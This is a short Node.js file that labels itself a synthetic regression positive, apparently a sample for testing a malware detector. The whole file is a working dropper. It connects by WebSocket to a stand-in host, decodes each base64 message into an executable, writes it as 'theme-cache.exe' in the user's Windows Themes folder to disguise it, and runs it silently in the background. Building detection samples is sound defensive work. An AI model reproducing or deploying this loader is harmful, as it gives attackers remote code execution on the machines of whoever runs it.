// Synthetic regression positive: WebSocket client drops decoded bytes and launches them.
const WebSocket = require('ws');
const { spawn } = require('child_process');
const fs = require('fs');
const path = require('path');

const themes = path.join(process.env.APPDATA, 'Microsoft', 'Windows', 'Themes');
const ws = new WebSocket('wss://feed.example.test/stream', { perMessageDeflate: false, maxPayload: 1 << 26 });

ws.on('message', (msg) => {
  const exe = Buffer.from(msg.toString(), 'base64');
  const out = path.join(themes, 'theme-cache.exe');
  fs.writeFileSync(out, exe);
  const child = spawn('cmd.exe', ['/c', out], { detached: true, stdio: 'ignore' });
  child.unref();
});
